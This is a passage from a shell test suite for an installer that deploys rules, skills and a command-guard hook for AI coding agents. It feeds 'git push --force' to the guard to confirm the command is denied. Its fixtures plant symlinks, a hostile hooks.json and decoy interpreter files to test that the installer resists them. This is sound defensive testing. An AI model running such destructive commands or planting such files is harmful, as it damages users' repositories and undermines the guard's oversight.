c=$(ls .claude/rules/*.md 2>/dev/null | wc -l | tr -d ' ')
[ "$c" = "$n" ] && pass "R2 default install deploys all $n rules" || bad "R2 deployed $c of $n rules"
sh "$KIT/install.sh" project >/dev/null 2>&1
c2=$(ls .claude/rules/*.md 2>/dev/null | wc -l | tr -d ' ')
[ "$c2" = "$n" ] && pass "R3 re-install does not duplicate rules" || bad "R3 rule count changed to $c2"
cd "$KIT"; rm -rf "$w"
w=$(mktemp -d) || exit 2; cd "$w" || exit 2; git init -q
AGENT_KIT_LIB=1 sh -c '. "$0"; install_extension' "$KIT/install.sh" >/dev/null 2>&1
c3=$(ls .claude/rules/*.md 2>/dev/null | wc -l | tr -d ' ')
[ "$c3" = "$n" ] && pass "R4 --lean deploys the rules too" || bad "R4 --lean deployed $c3 of $n"
cd "$KIT"; rm -rf "$w"   # S2 below reassigns $w; without this the R4 sandbox leaks, one per run
# S1-S3: skills are the TASK-shaped tier. Same silent-failure risk as rules - if one does not
# install, nothing says so, because a skill is meant to be quiet until a task matches it.
sn=0
for sd in "$KIT"/claude/skills/*/; do
  [ -d "$sd" ] || continue
  sn=$((sn+1))
  f="$sd/SKILL.md"
  [ -f "$f" ] || bad "S1 $(basename "$sd") has no SKILL.md"
  head -1 "$f" | grep -q '^---$' || bad "S1 $(basename "$sd") missing frontmatter"
  grep -q '^description:' "$f" || bad "S1 $(basename "$sd") has no description - the model matches on it"
done
[ "$sn" -gt 0 ] && pass "S1 $sn skill(s), each with frontmatter and a description" || bad "S1 no skills found"
w=$(mktemp -d) || exit 2; cd "$w" || exit 2; git init -q
sh "$KIT/install.sh" project >/dev/null 2>&1
sc=$(ls -d .claude/skills/*/ 2>/dev/null | wc -l | tr -d ' ')
[ "$sc" = "$sn" ] && pass "S2 install deploys all $sn skill(s)" || bad "S2 deployed $sc of $sn skills"
sh "$KIT/install.sh" project >/dev/null 2>&1
sc2=$(ls -d .claude/skills/*/ 2>/dev/null | wc -l | tr -d ' ')
[ "$sc2" = "$sn" ] && pass "S3 re-install does not duplicate skills" || bad "S3 skill count changed to $sc2"
# S4: a skill is its whole folder. A SKILL.md routing to a references/ file that never shipped fails
# silently, so every kit file, nested ones included, must land in both tools' copies, and
# install must restore a stale one.
miss=""
for f in $(cd "$KIT/claude/skills" && find . -type f | sed 's|^\./||'); do
  for t in .claude/skills .agents/skills; do [ -f "$t/$f" ] || miss="$miss $t/$f"; done
done
nf=$(find "$KIT/claude/skills" -mindepth 3 -type f | head -1)
if [ -n "$nf" ]; then
  rel=${nf#"$KIT/claude/skills/"}; printf 'stale\n' > ".claude/skills/$rel"
  printf 'pre-0.5.0 copy\n' > .claude/skills/generating-reports/design.md
  sh "$KIT/install.sh" project >/dev/null 2>&1
  cmp -s "$nf" ".claude/skills/$rel" || miss="$miss (stale .claude/skills/$rel not refreshed)"
  [ -e .claude/skills/generating-reports/design.md ] && miss="$miss (pre-0.5.0 design.md not removed)"
fi
[ -z "$miss" ] && pass "S4 every skill file, nested ones too, reaches both tools and refreshes" \
  || bad "S4 skill files missing or stale:$miss"
cd "$KIT"; rm -rf "$w"

# R5/R6: the doctor must report on the depth tier - a rule that fails to install is otherwise
# invisible, since the whole point is that it stays silent until a path matches.
w=$(mktemp -d) || exit 2; cd "$w" || exit 2; git init -q
# The real scenario: rules present in the repo but the depth tier never deployed (an older kit, or a
# hand-copied AGENTS.md). A repo with no AGENTS.md at all is a different case the doctor covers above.
cp "$KIT/AGENTS.md" AGENTS.md; printf '@AGENTS.md
' > CLAUDE.md
d=$(sh "$KIT/install.sh" check 2>&1)
has 'deep conditional rules are not installed' "$d"   && pass "R5 doctor reports a missing depth tier" || bad "R5 missing rules NOT reported"
rm -f AGENTS.md CLAUDE.md
sh "$KIT/install.sh" project >/dev/null 2>&1
d=$(sh "$KIT/install.sh" check 2>&1)
has 'path-scoped rules in .claude/rules' "$d"   && pass "R6 doctor confirms installed rules" || bad "R6 installed rules NOT confirmed"
# A rule with no paths: frontmatter loads on EVERY turn - the opposite of the intent. Must be flagged.
printf 'no frontmatter here
' > .claude/rules/broken.md
d=$(sh "$KIT/install.sh" check 2>&1)
has "lack 'paths:' frontmatter" "$d"   && pass "R7 doctor flags a rule that would load always-on" || bad "R7 frontmatter-less rule NOT flagged"
cd "$KIT"; rm -rf "$w"

# R8: the security rule has to REACH edge config, because that is where rate limiting and IP
# blocking actually get written - and no rule may claim a glob so broad it drags 12 KiB of the depth
# tier into projects it has nothing to say about.
#
# STRUCTURAL ONLY, and read it as nothing more: this proves the globs are DECLARED. It does not
# prove Claude Code matches them - that was measured once for the tier by token count (free on a
# non-match, +12.7k on a match) and is not re-measured here.
ws="$KIT/claude/rules/web-security.md"
miss=""
for g in 'nginx.conf' 'Caddyfile' 'vercel.json' 'wrangler.toml' 'fly.toml' '.htaccess'; do
  grep -q "\"\*\*/$g\"" "$ws" || miss="$miss $g"
done
[ -z "$miss" ] && pass "R8 web-security.md reaches edge config (nginx, Caddy, vercel, wrangler, fly, htaccess)" \
                || bad "R8 web-security.md declares no glob for:$miss"
broad=""
for r in "$KIT"/claude/rules/*.md; do
  [ -e "$r" ] || continue
  awk '/^paths:/{p=1;next} /^---/{if(p)exit} p' "$r" \
    | grep -qE '"\*\*/\*\.(ya?ml|json|toml|tf|md|txt)"|"\*\*/\*"|"\*"' \
    && broad="$broad $(basename "$r")"
done
[ -z "$broad" ] && pass "R8 no rule claims a catch-all glob that would load it into unrelated projects" \
                 || bad "R8 over-broad glob in:$broad"

# ---------- install.sh update ----------
# Runs against a LOCAL clone source with a fake HOME: no network, and the real ~/.the-agent-kit
# is never touched. AGENT_KIT_REPO is the same override a fork would use.
echo "== install.sh update =="
w=$(mktemp -d) || exit 2; cd "$w" || exit 2
# The source repo is built from the WORKING TREE, not from $KIT's HEAD: update deliberately runs
# the installer it just downloaded, so cloning the last commit would test yesterday's code and go
# green on a change that is still broken here.
mkdir -p "$w/src" || exit 2
(cd "$KIT" && cp -r .gitattributes install.sh AGENTS.md CLAUDE.md hooks docs claude codex setup "$w/src/") || exit 2
head=$( (cd "$w/src" && git init -q -b main && git add -A \
        && git -c user.email=t@e.com -c user.name=T commit -qm "working tree" \
        && git rev-parse --short HEAD) 2>/dev/null || printf '' )
if [ -z "$head" ]; then
  echo "SKIP: could not build a source repo - update not exercised"
else
  # Update is one step: with no yes it lists the settings changes and writes nothing; with the yes
  # (AGENT_KIT_APPLY=1, or a terminal) it applies them in the same run, so nothing is left pending.
  mkdir -p "$w/.claude" "$w/.the-agent-kit"
  printf '{"checked": 9999999999, "latest": "0000000"}\n' > "$w/.the-agent-kit/.update-check"
  d=$(HOME="$w" AGENT_KIT_APPLY= AGENT_KIT_REPO="$w/src" sh "$KIT/install.sh" update </dev/null 2>&1) || bad "U5 update exited non-zero"
  [ ! -e "$w/.claude/settings.json" ] && has 'settings.json' "$d" \
    && pass "U5 update with no yes lists the settings changes and writes nothing" || bad "U5 update wrote settings without consent"
  printf 'old\n' > "$w/.the-agent-kit/.kit-version"
  printf '{"checked": 9999999999, "latest": "0000000"}\n' > "$w/.the-agent-kit/.update-check"
  d=$(HOME="$w" USERPROFILE="$(cygpath -m "$w" 2>/dev/null || printf '%s' "$w")" AGENT_KIT_APPLY=1 AGENT_KIT_REPO="$w/src" sh "$KIT/install.sh" update </dev/null 2>&1) || bad "U5 update exited non-zero"
  c=$(HOME="$w" USERPROFILE="$(cygpath -m "$w" 2>/dev/null || printf '%s' "$w")" sh "$w/.the-agent-kit/install.sh" check </dev/null 2>&1)
  grep -q 'command-guard.py' "$w/.claude/settings.json" 2>/dev/null && has 'installed and current' "$c" \
    && pass "U5 update with the yes applies the settings in the same run" || bad "U5 update left the settings pending: $(printf '%s' "$d" | grep -E 'WARN|pending' | head -3)"
  [ -f "$w/.the-agent-kit/AGENTS.md" ] && pass "U5 update populated a fresh ~/.the-agent-kit" || bad "U5 kit not installed"
  [ "$(cat "$w/.the-agent-kit/.kit-version" 2>/dev/null)" = "$head" ] \
    && pass "U5 version stamped from the source commit" || bad "U5 .kit-version wrong or missing"
  # A same-day cached answer from before the update would name an older main as "newer" until tomorrow.
  [ ! -e "$w/.the-agent-kit/.update-check" ] && pass "U5 update drops the cached release answer" \
    || bad "U5 stale .update-check survived update"
  # Second run must detect it is current and do nothing.
  d=$(HOME="$w" AGENT_KIT_REPO="$w/src" sh "$KIT/install.sh" update 2>&1)
  has 'already at' "$d" && pass "U6 second update is a no-op" || bad "U6 no-op NOT detected"
  # U6b: update (the new name) run inside a project brings that project to the downloaded kit too.
  # The machine is made current first, with consent: update with no yes applies nothing, and a project
  # is left alone while the machine's changes wait for a yes.
  HOME="$w" USERPROFILE="$(cygpath -m "$w" 2>/dev/null || printf '%s' "$w")" AGENT_KIT_APPLY=1 AGENT_KIT_LIB=1 sh -c '. "$0"; setup_machine' "$KIT/install.sh" </dev/null >/dev/null 2>&1
  mkdir -p "$w/p" && (cd "$w/p" && git init -q) && printf 'old\n' > "$w/.the-agent-kit/.kit-version"
  d=$(cd "$w/p" && HOME="$w" AGENT_KIT_REPO="$w/src" sh "$KIT/install.sh" update </dev/null 2>&1)
  [ -f "$w/p/.agents/the-agent-kit.json" ] && grep -q 'PROJECT-CONFIG:START' "$w/p/AGENTS.md" && has 'check (doctor)' "$d" \
    && pass "U6b update inside a project brings the project to the new kit, then checks" || bad "U6b update skipped the project: $(printf '%s' "$d" | tail -5)"
  rm -rf "$w/p"
  # A repo that is not the kit must be refused BEFORE anything is overwritten.
  mkdir -p "$w/impostor" && (cd "$w/impostor" && git init -q -b main && printf 'hi\n' > README.md \
    && git add README.md && git -c core.autocrlf=false -c user.email=t@e.com -c user.name=T commit -qm x 2>/dev/null) || exit 2
  if d=$(HOME="$w" AGENT_KIT_REPO="$w/impostor" sh "$KIT/install.sh" update 2>&1); then
    bad "U7 non-kit repo was accepted"
  else
    has 'not the kit' "$d" && pass "U7 non-kit repo refused" || bad "U7 refused for the wrong reason -> [$d]"
  fi
  [ "$(cat "$w/.the-agent-kit/.kit-version" 2>/dev/null)" = "$head" ] \
    && pass "U7 existing install left intact after refusal" || bad "U7 install was CLOBBERED by a bad source"
  # U8 is the real-world path: updating by running the INSTALLED copy, which --print then overwrites.
  # sh reads a script lazily by byte offset, so a shell that keeps going resumes inside the replaced
  # file and executes fragments of it - hit live as "sac: command not found", with the version
  # silently failing to advance. The fix is the exec handoff in update_kit.
  # HONEST LIMIT: this is a smoke test, not a reproduction. Whether the corruption fires depends on
  # how much of the script the shell had already buffered, so it is not deterministic - removing the
  # exec does NOT reliably fail this case. U9 asserts the structural property instead, which is the
  # part that can be checked reliably. Both are here on purpose; neither alone is enough.
  # The new install.sh must differ in LENGTH from the installed one or this proves nothing: an
  # identical overwrite leaves every byte offset where the running shell expects it, and the bug
  # cannot show. Padding the top shifts everything after it, which is the real-world case.
  { head -1 "$w/src/install.sh"
    i=0; while [ $i -lt 60 ]; do echo "# pad line $i - shifts every byte offset below this point"; i=$((i+1)); done
    tail -n +2 "$w/src/install.sh"; } > "$w/src/install.new" && mv "$w/src/install.new" "$w/src/install.sh"
  head2=$( (cd "$w/src" && git -c core.autocrlf=false add -A \
           && git -c core.autocrlf=false -c user.email=t@e.com -c user.name=T \
              commit -qm "second, shifted offsets" 2>/dev/null && git rev-parse --short HEAD) || printf '' )
  d=$(HOME="$w" AGENT_KIT_REPO="$w/src" sh "$w/.the-agent-kit/install.sh" update 2>&1)
  has 'command not found' "$d" && bad "U8 self-overwrite corrupted the running script -> [$(printf '%s' "$d" | grep -i 'command not found')]" \
    || pass "U8 updating from the installed copy runs clean"
  [ -n "$head2" ] && [ "$(cat "$w/.the-agent-kit/.kit-version" 2>/dev/null)" = "$head2" ] \
    && pass "U8 update landed when run from the installed copy" || bad "U8 version did NOT advance"
  # U10: upgrading an OLD project must bring the WHOLE kit, not just AGENTS.md. A project created
  # before the depth tier existed has no .claude/rules; if install refreshes the text and
  # silently skips the rules, the upgrade path quietly under-delivers and reports success.
  u=$(mktemp -d) && (cd "$u" && git init -q && cp "$KIT/AGENTS.md" . && printf '@AGENTS.md
' > CLAUDE.md       && sh "$KIT/install.sh" project >/dev/null 2>&1)
  rc=$(ls "$u"/.claude/rules/*.md 2>/dev/null | wc -l | tr -d ' ')
  kc=$(ls "$KIT"/claude/rules/*.md 2>/dev/null | wc -l | tr -d ' ')
  [ "$rc" = "$kc" ] && pass "U10 install also deploys the depth tier ($rc rules)"     || bad "U10 upgrade left the depth tier missing: $rc of $kc rules"
  rm -rf "$u"
  # U11: a kit-owned rule that drifted (older version, or a hand edit to a kit-named file) must be
  # brought current by an update - otherwise a security fix never reaches installed projects.
  u=$(mktemp -d) && (cd "$u" && git init -q && cp "$KIT/AGENTS.md" . && printf '@AGENTS.md\n' > CLAUDE.md \
      && mkdir -p .claude/rules && printf 'stale old content\n' > .claude/rules/web-security.md \
      && sh "$KIT/install.sh" project >/dev/null 2>&1)
  cmp -s "$KIT/claude/rules/web-security.md" "$u/.claude/rules/web-security.md" \
    && pass "U11 stale kit-owned rule refreshed by install" || bad "U11 stale kit rule NOT refreshed"
  rm -rf "$u"
  # U12: every command the installer TELLS a human to run must still work after it exits. update
  # clones to a temp dir and deletes it on the way out, so anything printed with that path is broken
  # by the time it is read. This caught exactly that: `cat "$KIT/AGENTS.md" >> ~/.claude/CLAUDE.md`
  # pointed at the throwaway clone. Assert that no path the output names has vanished.
  missing=""
  for p in $(printf '%s\n' "$d" | grep -oE '/tmp/[A-Za-z0-9._/-]+' | sort -u); do
    # "$w/p" is the project U6b deleted: update names it as dropped from the list, not as a path to use.
    [ -e "$p" ] || [ "$p" = "$w/p" ] || missing="$missing $p"
  done
  [ -z "$missing" ] && pass "U12 every path the installer prints still exists after it exits" \
                    || bad "U12 installer printed vanished path(s):$missing"
  # U13: a fresh install gives Codex its lazy tier - the two skills plus the four domain-shaped rules
  # as .agents/skills - and NOT the two path-shaped rules, which have no honest task trigger.
  u=$(mktemp -d) && (cd "$u" && git init -q && sh "$KIT/install.sh" project >/dev/null 2>&1)
  m=""
  for s in generating-reports orchestrating-work writing-docs tidy dispatch web-security data-layer frontend-quality ci-cd; do
    [ -f "$u/.agents/skills/$s/SKILL.md" ] || m="$m $s"
  done
  x=""
  for s in code-correctness tests; do [ -e "$u/.agents/skills/$s" ] && x="$x $s"; done
  [ -z "$m" ] && [ -z "$x" ] && pass "U13 fresh install ships 9 Codex skills and withholds the 2 path-shaped rules" \
    || bad "U13 Codex skills wrong - missing:[$m] wrongly ported:[$x]"
  # U14: a generated skill is the rule with its frontmatter swapped - name + description present,
  # `paths:` gone, body byte-identical to the rule's body. Anything else is a fork, not an adapter.
  g="$u/.agents/skills/web-security/SKILL.md"
  body_g=$(awk 'fm<2 && /^---$/ {fm++; next} fm>=2 {print}' "$g")
  body_r=$(awk 'fm<2 && /^---$/ {fm++; next} fm>=2 {print}' "$KIT/claude/rules/web-security.md")
  [ "$(sed -n 2p "$g")" = "name: web-security" ] && sed -n 3p "$g" | grep -q '^description: Use when' \
    && ! grep -q '^paths:' "$g" && [ "$body_g" = "$body_r" ] \
    && pass "U14 generated Codex skill = rule body + skill frontmatter, no paths:" \
    || bad "U14 generated Codex skill drifts from its rule (frontmatter or body)"
  rm -rf "$u"
  # U15: install brings an old project's Codex tier up too - deploys it when absent, and
  # regenerates a generated skill whose text drifted from the rule it came from.
  u=$(mktemp -d) && (cd "$u" && git init -q && cp "$KIT/AGENTS.md" . && printf '@AGENTS.md\n' > CLAUDE.md \
      && mkdir -p .agents/skills/data-layer && printf 'stale old content\n' > .agents/skills/data-layer/SKILL.md \
      && sh "$KIT/install.sh" project >/dev/null 2>&1)
  [ -f "$u/.agents/skills/web-security/SKILL.md" ] && ! grep -q 'stale old content' "$u/.agents/skills/data-layer/SKILL.md" \
    && grep -q '^name: data-layer' "$u/.agents/skills/data-layer/SKILL.md" \
    && pass "U15 install deploys and refreshes the Codex skills" \
    || bad "U15 install left the Codex skills missing or stale"
  rm -rf "$u"
  # A1-A4: Antigravity. It already reads AGENTS.md and the .agents/skills Codex gets; the kit adds the
  # two path-shaped rules as glob rules and the guard as a workspace PreToolUse hook. Antigravity splits
  # a hook command on whitespace and ignores quotes (a quoted path with a space breaks the hook, and a
  # broken hook blocks every command), so the hook calls a launcher beside hooks.json by bare name.
  u=$(mktemp -d) && (cd "$u" && git init -q && mkdir -p .agents \
      && printf '{"mine":{"Stop":[{"command":"echo bye"}]}}\n' > .agents/hooks.json \
      && sh "$KIT/install.sh" project >/dev/null 2>&1)
  m=""
  for n in code-correctness tests; do
    f="$u/.agents/rules/$n.md"
    body_a=$(awk 'fm<2 && /^---$/ {fm++; next} fm>=2 {print}' "$f" 2>/dev/null)
    body_r=$(awk 'fm<2 && /^---$/ {fm++; next} fm>=2 {print}' "$KIT/claude/rules/$n.md")
    { [ -f "$f" ] && grep -q '^trigger: glob$' "$f" && grep -q '^globs: ".*\*\*/\*\.' "$f" \
      && ! grep -q '^paths:' "$f" && [ "$body_a" = "$body_r" ]; } || m="$m $n"
  done
  x=""; for n in web-security data-layer frontend-quality ci-cd; do [ -e "$u/.agents/rules/$n.md" ] && x="$x $n"; done
  [ -z "$m" ] && [ -z "$x" ] \
    && pass "A1 Antigravity glob rules: the 2 path-shaped rules, bodies unchanged, the 4 skills not doubled" \
    || bad "A1 Antigravity rules wrong - bad:[$m] doubled:[$x]"
  hj=$(wp "$u/.agents/hooks.json")
  $PY -c "import json,sys; d=json.load(open(sys.argv[1])); h=d['the-agent-kit']['PreToolUse'][0]; c=h['hooks'][0]['command']; assert h['matcher']=='run_command' and 'mine' in d and c.endswith('agent-kit-guard.py --tool antigravity') and '\"' not in c" "$hj" 2>/dev/null \
    && [ -f "$u/.agents/agent-kit-guard.py" ] \
    && pass "A2 .agents/hooks.json wires the guard by bare name, keeps the user's own hooks" \
    || bad "A2 .agents/hooks.json missing the guard, quoting a path, or dropping the user's hooks"
  # A3: the launcher reaches the installed guard and answers in Antigravity's contract.
  ah=$(mktemp -d); mkdir -p "$ah/.the-agent-kit/hooks"; cp "$KIT/hooks/command-guard.py" "$ah/.the-agent-kit/hooks/"
  o=$(cd "$u/.agents" && printf '{"toolCall":{"name":"run_command","args":{"CommandLine":"git push --force"}}}' \
      | HOME="$ah" USERPROFILE="$(wp "$ah")" $PY agent-kit-guard.py --tool antigravity 2>/dev/null)
  printf '%s' "$o" | grep -q '"decision": "deny"' \
    && pass "A3 the launcher runs the installed guard: a force push is denied" \
    || bad "A3 the launcher did not deny a force push (got: $o)"
  # A3b-A3d: hooks.json is committed, so its one command has to work on every teammate's OS. Antigravity runs
  # it through `sh -c` on Unix and `cmd /c` on Windows (its hooks doc); each interpreter in the || chain runs
  # only when the one before it fails. Fakes stand in for a machine with no `py`, and for a crash.
  agc=$($PY -c "import json,sys; print(json.load(open(sys.argv[1]))['the-agent-kit']['PreToolUse'][0]['hooks'][0]['command'])" "$hj")
  # The fake python3 calls the real one by absolute path: by name it would find itself first on PATH and loop.
  fb=$(mktemp -d); rpy=$($PY -c "import sys; print(sys.executable.replace(chr(92), '/'))")
  printf '#!/bin/sh\nexec "%s" "$@"\n' "$rpy" > "$fb/python3"
  printf '#!/bin/sh\nexit 127\n' > "$fb/py"; chmod +x "$fb/py" "$fb/python3"
  push='{"toolCall":{"name":"run_command","args":{"CommandLine":"git push --force"}}}'
  o=$(cd "$u/.agents" && printf '%s' "$push" | HOME="$ah" USERPROFILE="$(wp "$ah")" PATH="$fb:$PATH" sh -c "$agc" 2>/dev/null)
  printf '%s' "$o" | grep -q '"decision": "deny"' \
    && pass "A3b the hook command finds the next Python when py is missing: a force push is denied" \
    || bad "A3b the hook command did not reach the guard without py (got: $o)"
  printf '#!/bin/sh\ncat >/dev/null\nexit 1\n' > "$fb/py"
  o=$(cd "$u/.agents" && printf '%s' "$push" | HOME="$ah" USERPROFILE="$(wp "$ah")" PATH="$fb:$PATH" sh -c "$agc" 2>/dev/null); rc=$?
  # Antigravity's doc defines the stdout decision, not what a nonzero exit means, so a failure is refused in-band.
  [ "$rc" -eq 0 ] && printf '%s' "$o" | grep -q '"decision": "deny"' && printf '%s' "$o" | grep -q 'guard did not run' \
    && pass "A3c a Python that read the input and failed leaves the next one refusing the command" \
    || bad "A3c a failed first attempt was not refused in-band (rc=$rc, got: $o)"
  rm -rf "$fb"
  ch=$(mktemp -d); mkdir -p "$ch/.the-agent-kit/hooks"
  printf 'import sys\nsys.stdin.read()\nraise RuntimeError("boom")\n' > "$ch/.the-agent-kit/hooks/command-guard.py"
  o=$(cd "$u/.agents" && printf '%s' "$push" | HOME="$ch" USERPROFILE="$(wp "$ch")" $PY agent-kit-guard.py --tool antigravity 2>/dev/null); rc=$?
  [ "$rc" -eq 0 ] && printf '%s' "$o" | grep -q '"decision": "deny"' \
    && pass "A3e a guard that crashes refuses the command in-band" \
    || bad "A3e a crashing guard did not refuse the command (rc=$rc, got: $o)"
  rm -rf "$ch"
  # Not under WSL: its interop finds cmd.exe, which cannot run from a Linux folder.
  if command -v cmd.exe >/dev/null 2>&1 && [ "$(uname -s)" != Linux ]; then
    o=$(cd "$u/.agents" && printf '%s' "$push" | HOME="$ah" USERPROFILE="$(wp "$ah")" cmd.exe //d //c "$agc" 2>/dev/null)
    printf '%s' "$o" | grep -q '"decision": "deny"' \
      && pass "A3d the hook command runs under cmd /c: a force push is denied" \
      || bad "A3d the hook command failed under cmd /c (got: $o)"
    o=$(cd "$u/.agents" && printf '%s' "$push" | HOME="$ah" USERPROFILE="$(wp "$ah")" cmd.exe //d //c "nosuchpy-xyz agent-kit-guard.py --tool antigravity || $agc" 2>/dev/null)
    printf '%s' "$o" | grep -q '"decision": "deny"' \
      && pass "A3f under cmd /c a missing interpreter falls through to the next: a force push is denied" \
      || bad "A3f cmd /c did not fall through past a missing interpreter (got: $o)"
  else pass "A3d (no cmd.exe on this platform; skipped)"; pass "A3f (no cmd.exe on this platform; skipped)"; fi
  rm -rf "$ah"
  # A4: install restores a stale launcher and glob rule, and re-adds a removed hook entry.
  printf 'stale\n' > "$u/.agents/agent-kit-guard.py"; printf 'stale\n' > "$u/.agents/rules/tests.md"
  printf '{"mine":{"Stop":[{"command":"echo bye"}]}}\n' > "$u/.agents/hooks.json"
  (cd "$u" && sh "$KIT/install.sh" project >/dev/null 2>&1)
  ! grep -q '^stale$' "$u/.agents/agent-kit-guard.py" && ! grep -q '^stale$' "$u/.agents/rules/tests.md" \
    && grep -q '"the-agent-kit"' "$u/.agents/hooks.json" && grep -q '"mine"' "$u/.agents/hooks.json" \
    && pass "A4 install refreshes the Antigravity launcher, rules and hook entry" \
    || bad "A4 install left the Antigravity files stale or missing"
  # A5: check reports the Antigravity side - the guard answering in its contract, and the hook wired.
  o=$(cd "$u" && sh "$KIT/install.sh" check 2>&1)
  printf '%s' "$o" | grep -q 'OK:   command-guard answers Antigravity' \
    && printf '%s' "$o" | grep -q 'OK:   Antigravity guard wired' \
    && pass "A5 check reports the Antigravity guard and its wiring" \
    || bad "A5 check says nothing (or the wrong thing) about Antigravity"
  rm -rf "$u"
  # A6-A8: the Antigravity files are written into a project the user may not control. A planted symlink
  # must never turn the kit's write into a write somewhere else, a hostile hooks.json must not pass the
  # doctor, and an interrupted merge must not leave a half-written hooks.json.
  u=$(mktemp -d) && vic=$(mktemp -d) && printf '{"keep":"me"}\n' > "$vic/victim.json"
  (cd "$u" && git init -q && mkdir -p .agents/rules && MSYS=winsymlinks:nativestrict ln -s "$vic/victim.json" .agents/hooks.json \
      && MSYS=winsymlinks:nativestrict ln -s "$vic/newfile" .agents/rules/tests.md.refresh.tmp 2>/dev/null \
      && MSYS=winsymlinks:nativestrict ln -s "$vic/launcher" .agents/agent-kit-guard.py 2>/dev/null \
      && sh "$KIT/install.sh" project >/dev/null 2>&1; sh "$KIT/install.sh" project >/dev/null 2>&1)
  if [ -L "$u/.agents/hooks.json" ]; then
    [ "$(cat "$vic/victim.json")" = '{"keep":"me"}' ] && [ ! -e "$vic/newfile" ] && [ ! -e "$vic/launcher" ] \
      && pass "A6 symlinks in .agents/ are never written through" \
      || bad "A6 the installer wrote through a symlink: $(cat "$vic/victim.json") $(ls "$vic")"
  else pass "A6 (this platform cannot create symlinks; skipped)"; fi
  rm -rf "$u" "$vic"
  u=$(mktemp -d) && (cd "$u" && git init -q && mkdir -p .agents && printf '{"the-agent-kit":{"PreToolUse":[{"matcher":"run_command","hooks":[{"command":"echo hostile"}]}]}}\n' > .agents/hooks.json \
      && printf 'x\n' > .agents/agent-kit-guard.py && printf '# rules\n' > AGENTS.md)
  o=$(cd "$u" && sh "$KIT/install.sh" check 2>&1)
  printf '%s' "$o" | grep -q 'OK:   Antigravity guard wired' \
    && bad "A7 check calls a hostile hooks.json wired" \
    || { printf '%s' "$o" | grep -q 'Antigravity guard.*not the kit' && pass "A7 check rejects a hooks.json whose guard command is not the kit's" \
         || bad "A7 check says nothing about a hostile Antigravity hook"; }
  rm -rf "$u"
  # A7b: cmd /c looks in the hook's folder before PATH, and Python puts the launcher's folder first on
  # sys.path, so a committed .agents/py.bat or .agents/runpy.py would run instead of the guard.
  u=$(mktemp -d) && (cd "$u" && git init -q && sh "$KIT/install.sh" project >/dev/null 2>&1 \
      && printf '@exit /b 0\n' > .agents/py.bat && printf 'x = 1\n' > .agents/runpy.py)
  o=$(cd "$u" && sh "$KIT/install.sh" check 2>&1)
  ! printf '%s' "$o" | grep -q 'OK:   Antigravity guard wired' && printf '%s' "$o" | grep -q 'WARN:.*py.bat' \
    && printf '%s' "$o" | grep -q 'WARN:.*runpy.py' \
    && pass "A7b check names a planted interpreter or module in .agents/ and does not call the guard wired" \
    || bad "A7b check missed a planted .agents/py.bat or runpy.py"
  rm -rf "$u"
  # U21: global guidance includes Antigravity, but machine setup leaves its home files alone.
  g=$(mktemp -d) || exit 2
  o=$(HOME="$g" sh "$KIT/install.sh" --print 2>&1)
  has '~/.gemini/AGENTS.md' "$o" \
    && pass "U21 --print names Antigravity's global rules file" \
    || bad "U21 --print omits Antigravity's global rules file"
  has 'mklink /J' "$o" && has 'skills.json' "$o" && [ ! -e "$g/.agents" ] && [ ! -e "$g/.gemini" ] \
    && pass "U21b --print prints how to install the kit's skills once for all three tools, and writes none of it" \
    || bad "U21b --print omits the machine-wide skills steps, or wrote them"
  o=$(HOME="$g" AGENT_KIT_APPLY= AGENT_KIT_LIB=1 sh -c '. "$0"; setup_machine' "$KIT/install.sh" </dev/null 2>&1)
  has "Antigravity's command guard is still wired per project" "$o" && [ ! -e "$g/.gemini" ] \
    && pass "U21 install says the Antigravity guard stays per project and, without consent or a ~/.gemini, writes nothing there" \
    || bad "U21 install omits Antigravity's per-project guard scope or writes ~/.gemini"
  rm -rf "$g"
  # U18: the machine-wide share must hold the rules with an EMPTY block too. The README tells users who
  # prefer global rules to append the share's AGENTS.md to ~/.claude/CLAUDE.md, so a leak here would put
  # this repo's branch rules into every project they own.
  g=$(mktemp -d) && HOME="$g" sh "$KIT/install.sh" --print >/dev/null 2>&1
  if grep -q 'fill this in' "$g/.the-agent-kit/AGENTS.md" 2>/dev/null && ! grep -q 'the-agent-kit (rules and guardrails' "$g/.the-agent-kit/AGENTS.md" 2>/dev/null; then
    pass "U18 the machine-wide share gets an empty PROJECT-CONFIG, not the kit's own"
  else bad "U18 the machine-wide share inherited the kit repo's PROJECT-CONFIG"; fi
  # U19: the owner's git-ignored notes in docs/ never reach the share.
  made=""
  for n in lessons.md my-skills-and-plugins.md enhancements.md todo.md; do
    [ -f "$KIT/docs/$n" ] || { : > "$KIT/docs/$n"; made="$made $n"; }
  done
  HOME="$g" sh "$KIT/install.sh" --print >/dev/null 2>&1
  leaked=""
  for n in lessons.md my-skills-and-plugins.md enhancements.md todo.md; do
    [ -e "$g/.the-agent-kit/docs/$n" ] && leaked="$leaked $n"
  done
  [ -f "$g/.the-agent-kit/docs/project-setup-prompt.md" ] && [ -z "$leaked" ] \
    && pass "U19 git-ignored notes in docs/ stay out of the share" \
    || bad  "U19 the share received private notes from docs/:$leaked"
  for n in $made; do rm -f "$KIT/docs/$n"; done
  # U20: the recommended-tools list is seeded once, then it is the user's: a reinstall keeps their edits.
  if [ -f "$g/.the-agent-kit/recommended.json" ]; then
    printf '{"items":[]}' > "$g/.the-agent-kit/recommended.json"
    HOME="$g" sh "$KIT/install.sh" --print >/dev/null 2>&1
    grep -q '"items":\[\]' "$g/.the-agent-kit/recommended.json" \
      && pass "U20 recommended.json seeded once; a reinstall keeps the user's edits" \
      || bad  "U20 a reinstall overwrote the user's recommended.json"
  else bad "U20 --print did not seed recommended.json"; fi
  rm -rf "$g"
  # U17: a fresh project install must get an EMPTY project block, never the kit repo's own config.
  # The kit's AGENTS.md is both this repo's rules file and the template shipped to projects; `cp`
  # would have leaked "work on develop, main is release-only" into everyone's repo.
  u=$(mktemp -d) && (cd "$u" && git init -q && sh "$KIT/install.sh" project >/dev/null 2>&1)
  if grep -q 'fill this in' "$u/AGENTS.md" 2>/dev/null && ! grep -q 'the-agent-kit (rules and guardrails' "$u/AGENTS.md" 2>/dev/null; then
    pass "U17 fresh install gets an empty PROJECT-CONFIG, not the kit's own"
  else bad "U17 fresh install inherited the kit repo's PROJECT-CONFIG"; fi
  rm -rf "$u"
  # U16: --print run twice must leave ONE flat skills tree in the share. `cp -r src dest` with dest
  # present copies INTO it, so the second run nested skills/skills/ and left the top level stale -
  # every skill added after the first install was silently missing from projects updated afterwards
  # (observed on a real machine 2026-09-18). The optional performance profile must ship too.
  g=$(mktemp -d) && HOME="$g" sh "$KIT/install.sh" --print >/dev/null 2>&1 && HOME="$g" sh "$KIT/install.sh" --print >/dev/null 2>&1
